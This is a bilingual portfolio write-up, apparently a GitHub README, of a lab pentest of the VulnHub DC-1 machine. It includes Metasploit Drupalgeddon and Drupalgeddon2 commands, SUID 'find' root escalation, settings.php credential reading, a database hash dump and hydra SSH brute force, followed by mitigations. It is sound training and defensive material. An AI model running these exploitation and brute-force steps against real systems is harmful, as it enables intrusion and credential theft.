# Web pentest — DC-1 (VulnHub)

[🇪🇸 Español](README.md) · 🇬🇧 English

After the [Metasploitable2 pentest](../01-pentest-metasploitable2) and the [Active Directory lab](../02-active-directory-lab), I wanted a different kind of challenge: a machine **vulnerable through a web application**, attacked blind and from start to finish. I picked **DC-1**, from VulnHub, and put myself in the shoes of an external attacker who only knows the IP and has to discover everything up to **root**. Unlike the Active Directory lab, where I planted the vulnerabilities myself, here I had no idea what was wrong with the machine: I had to find it. This work is part of my preparation for the **eJPTv2** and of my portfolio.

> **Controlled, authorised environment.** DC-1 is a practice machine running in my lab, on an isolated host-only network with no access to the internet or my home network. None of these techniques should be used against systems you don't own.

> **Confidentiality.** Since DC-1 is a public VulnHub machine, the credentials and hashes shown here belong to the challenge itself, not to any real person. No personal data of mine is exposed; the IP addresses are private lab addresses.

> **Executive report (PDF).** This writeup is the technical version. The executive report, with professional layout, severity levels and mitigations, is here (in Spanish): **[Informe-ejecutivo-DC-1.pdf](Informe-ejecutivo-DC-1.pdf)**.

---

## Table of contents

- [1. Scope](#1-scope)
- [2. Methodology](#2-methodology)
- [3. Lab environment](#3-lab-environment)
- [4. Reconnaissance](#4-reconnaissance)
- [5. Web enumeration](#5-web-enumeration)
- [6. Entry path A — Drupalgeddon2 (RCE)](#6-entry-path-a--drupalgeddon2-rce)
- [7. Privilege escalation — SUID on find](#7-privilege-escalation--suid-on-find)
- [8. Post-exploitation — database and flag trail](#8-post-exploitation--database-and-flag-trail)
- [9. Entry path B — SQL injection (Drupalgeddon)](#9-entry-path-b--sql-injection-drupalgeddon)
- [10. Entry path C — SSH brute force](#10-entry-path-c--ssh-brute-force)
- [11. Findings summary](#11-findings-summary)
- [12. Recommendations and mitigations](#12-recommendations-and-mitigations)
- [13. Conclusions](#13-conclusions)
- [14. Tools](#14-tools)

---

## 1. Scope

- **Target:** the **DC-1** machine (VulnHub), vulnerable by design. IP `192.168.56.103`.
- **Attacker:** Kali Linux on the same host-only network (`192.168.56.102`).
- **Starting point:** full black box, **no credentials or prior information**. Only the IP.
- **Goal:** break in through the exposed services and escalate to `root`.
- **Authorisation:** my own lab, isolated from the internet.

## 2. Methodology

I followed every phase of a real attack, end to end:

1. **Reconnaissance** — discover ports and services.
2. **Web enumeration** — identify the application, its version and its paths.
3. **Exploitation** — abuse the flaws to get a shell.
4. **Privilege escalation** — from web user to `root`.
5. **Post-exploitation** — dump the database and collect the *flag* trail.
6. **Documentation** — findings, impact and mitigations.

Since the machine turned out to have **several entry paths**, I document them all: the first road to root isn't enough, a good report lists every flaw the defender has to fix.

## 3. Lab environment

- **Virtualisation:** VirtualBox.
- **Network:** isolated host-only (`192.168.56.0/24`), no internet access.
- **Machines:** Kali (attacker, `192.168.56.102`) and DC-1 (target, `192.168.56.103`). Kali also has a second NAT adapter, used only to look up documentation; DC-1 stays completely isolated.

## 4. Reconnaissance

First, a full port and service scan with nmap:

```bash
sudo nmap -p- -sCV -n 192.168.56.103
```

| Port | Service | What it tells us |
|---|---|---|
| 22 | SSH | Remote access (a possible entry path if credentials are weak) |
| 80 | HTTP | Web server → **main attack surface** |
| 111 | rpcbind | RPC port mapper |
| 43860 | RPC (dynamic port) | Service bound to rpcbind |

nmap's `http-robots` script also found a `robots.txt` with several directories. Port 80 was clearly the most promising path, so I started there.

> I used the **`-n`** option (no DNS resolution) because on this version of nmap the scan aborted with a resolver bug; it also runs faster.

## 5. Web enumeration

I enumerated port 80 with `whatweb`, `nikto` and `gobuster`. The server was an **Apache 2.2.22 (Debian)** serving a **Drupal** site. Paths such as `/user`, `/xmlrpc.php`, `/filter/tips` and the `LICENSE.txt` file confirmed the CMS.

```bash
gobuster dir -u http://192.168.56.103 -w /usr/share/wordlists/dirb/common.txt -s "200,301,302" -b ""
```

`gobuster` returned Drupal's typical structure (`/includes`, `/misc`, `/modules`, `/sites`, `/themes`, `/node`, `/user`…). It revealed no new hidden paths but confirmed the install. The key detail came from `CHANGELOG.txt`: it was **Drupal 7**.

> Identifying the CMS and its version was the decisive step. The installed Drupal 7 is below both patched thresholds —7.58 for Drupalgeddon2 and 7.32 for the SQL injection—, leaving it exposed to two critical, public and automated flaws.

## 6. Entry path A — Drupalgeddon2 (RCE)

Drupal 7 before 7.58 is vulnerable to **Drupalgeddon2 (CVE-2018-7600)**: it fails to sanitise certain parameters sent in *array* form, allowing **remote command execution without authentication**. I launched it with Metasploit:

```
msf6 > use exploit/unix/webapp/drupal_drupalgeddon2
msf6 > set RHOSTS 192.168.56.103
msf6 > set LHOST 192.168.56.102
msf6 > run
```

A Meterpreter session opened within seconds. `getuid` confirmed I was in as `www-data` (the web server user) and `sysinfo` revealed a **Debian box with a 3.2 kernel**:

![Meterpreter session as www-data after Drupalgeddon2, showing getuid and sysinfo output](img/drupalgeddon2-shell.png)

## 7. Privilege escalation — SUID on find

Once in as `www-data`, I searched for binaries with the **SUID** bit (they run with their owner's privileges, not mine):

```bash
find / -perm -4000 -type f 2>/dev/null
```

The list included **`/usr/bin/find`**. Because `find` can run commands with `-exec`, and it is owned by `root`, I could use it to spawn a root shell. The machine's `/bin/sh` rejected the `-p` option, so I used `/bin/bash`:

```bash
find . -exec /bin/bash -p \; -quit
id
# uid=33(www-data) gid=33(www-data) euid=0(root) groups=0(root),33(www-data)
```

![Root shell obtained through the SUID on find: id shows euid=0(root)](img/suid-find-root.png)

The `euid=0(root)` confirms the escalation. The machine's internal flag described this exact technique (*"Special PERMS will help FIND the passwd…"*), confirming it was the intended path. The final *flag* was in `/root/thefinalflag.txt`.

## 8. Post-exploitation — database and flag trail

Drupal's configuration file stores the database credentials in clear text:

```bash
cat /var/www/sites/default/settings.php   # dbuser / R0ck3t
```

With those credentials I logged into MySQL and dumped the users table. The database only listened locally, so this step is done from inside the machine itself:

```bash
mysql -u dbuser -pR0ck3t drupaldb -e "select uid,name,pass from users;"
```

The `admin` and `Fred` accounts showed up, with their emails and their Drupal 7 hashes (`$S$…`):

![Dump of the Drupal users table with the hashes of admin and Fred](img/db-dump-users.png)

I tried to crack the hashes with John and the rockyou wordlist:

```bash
john --format=Drupal7 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
```

They didn't fall within a reasonable time, and that's an interesting result: Drupal 7 uses strong hashing (SHA-512 with salt and 32,768 iterations), which makes mass dictionary cracking impractical even when you have the hashes. That's a good practice worth highlighting.

**Flag trail.** DC-1 hides five *flags* that guide the methodology: flag1 on the Drupal front page, **flag2** in `settings.php` (*"brute force and dictionary attacks aren't the only way in… what can you do with these credentials?"*), **flag3** in the database (*"Special PERMS will help FIND the passwd…"*), **flag4** in `/home/flag4` (*"can you use this same method to reach root?"*) and the final one in `/root`. Each points to the next step of the attack.

## 9. Entry path B — SQL injection (Drupalgeddon)

The same Drupal 7 is also vulnerable to the **original Drupalgeddon (CVE-2014-3704)**, a **pre-authentication SQL injection** in the login form: the database API builds prepared statements incorrectly and lets you inject SQL through an array of crafted keys, without being authenticated. I demonstrated it as a **second entry path**, independent of the first, with Metasploit:

```
msf6 > use exploit/multi/http/drupal_drupageddon
msf6 > set RHOSTS 192.168.56.103
msf6 > set LHOST 192.168.56.102
msf6 > run
```

Again a Meterpreter session as `www-data`, this time through the SQL injection:

![Second Meterpreter session obtained through the Drupalgeddon SQL injection](img/sqli-drupageddon.png)

> That the machine is exploitable through **two different vulnerabilities** matters for the report: they are two independent risks the defender has to fix.

## 10. Entry path C — SSH brute force

Port 22 was open, so I tried a **third path**, unrelated to the web. First I checked the real system users in `/etc/passwd` (the web users `admin` and `Fred` are not Linux accounts, so they're useless for SSH). The user `flag4` *is* a system account, and it turned out to have a weak password that `hydra` found by brute force:

```bash
hydra -l flag4 -P /usr/share/wordlists/rockyou.txt -t 4 -f ssh://192.168.56.103
# [22][ssh] login: flag4   password: orange
ssh flag4@192.168.56.103
```

Once in over SSH as `flag4`, I repeated the escalation through the SUID on `find` and returned to `root` (the prompt becomes `bash-4.2#`), closing the full chain through this path too:

![SSH access as flag4 and escalation to root through the SUID on find](img/ssh-flag4-root.png)

## 11. Findings summary

| # | Finding | Result | Severity |
|----|----------|-----------|-----------|
| 1 | Remote code execution — Drupalgeddon2 (CVE-2018-7600) | Shell as www-data | Critical |
| 2 | SQL injection — Drupalgeddon (CVE-2014-3704) | Shell as www-data | Critical |
| 3 | Privilege escalation via SUID on `find` | Root | High |
| 4 | SSH access with a weak password (brute force) | Access as flag4 → root | High |
| 5 | Sensitive data exposure in the database | Users and hashes dumped | Medium |
| 6 | Unnecessary RPC services exposed (rpcbind) | Not exploitable (hardening) | Low |
| 7 | Strong password hashing in Drupal 7 | Resisted cracking | Informational |

The telling part is that DC-1 could be compromised through **three independent paths** and all of them ended in `root`. The root cause is the same: a badly outdated Drupal, made worse by a misconfigured SUID bit and a weak SSH password.

## 12. Recommendations and mitigations

- **Update Drupal** to a supported version: it fixes both Drupalgeddon2 and the SQL injection at once.
- **Fix the SUID permissions:** remove the SUID bit from `find` (`chmod u-s /usr/bin/find`) and audit the remaining binaries.
- **Strengthen credentials:** robust passwords, SSH with public-key authentication and `fail2ban` against brute force.
- **Reduce the attack surface:** disable `rpcbind` and any unused services; filter them at the firewall.
- **Protect the data:** strict permissions on `settings.php`, a database user with minimal privileges and a database listening only on localhost.

## 13. Conclusions

DC-1 was my first full blind web pentest, and it let me practise the whole chain: reconnaissance, CMS identification, exploitation, escalation and post-exploitation. My takeaways:

- **Identifying the technology and its version is almost everything.** Once I knew it was Drupal 7, the rest was knowing which flaws that version carries.
- **One bad permission brings down the whole castle.** No kernel exploit was needed: a SUID on `find` turned any access into root.
- **Document every path, not just the first.** Geddon2, SQLi and SSH were three different doors; all three matter in the report.
- **Sometimes the interesting part is what does NOT fall:** the Drupal hashes resisting the dictionary is itself a positive finding.

## 14. Tools

- **VirtualBox** — lab virtualisation.
- **Kali Linux** — attack machine.
- **nmap** — port and service reconnaissance.
- **whatweb / nikto / gobuster** — web enumeration.
- **Metasploit Framework** — exploitation (Drupalgeddon2 and Drupalgeddon).
- **hydra** — SSH credential brute force.
- **John the Ripper** — attempt to crack the Drupal 7 hashes.

---

**References:** [CVE-2018-7600](https://nvd.nist.gov/vuln/detail/CVE-2018-7600) (Drupalgeddon2) · [CVE-2014-3704](https://nvd.nist.gov/vuln/detail/CVE-2014-3704) (Drupalgeddon, SQL injection) · Machine: DC-1 (VulnHub).
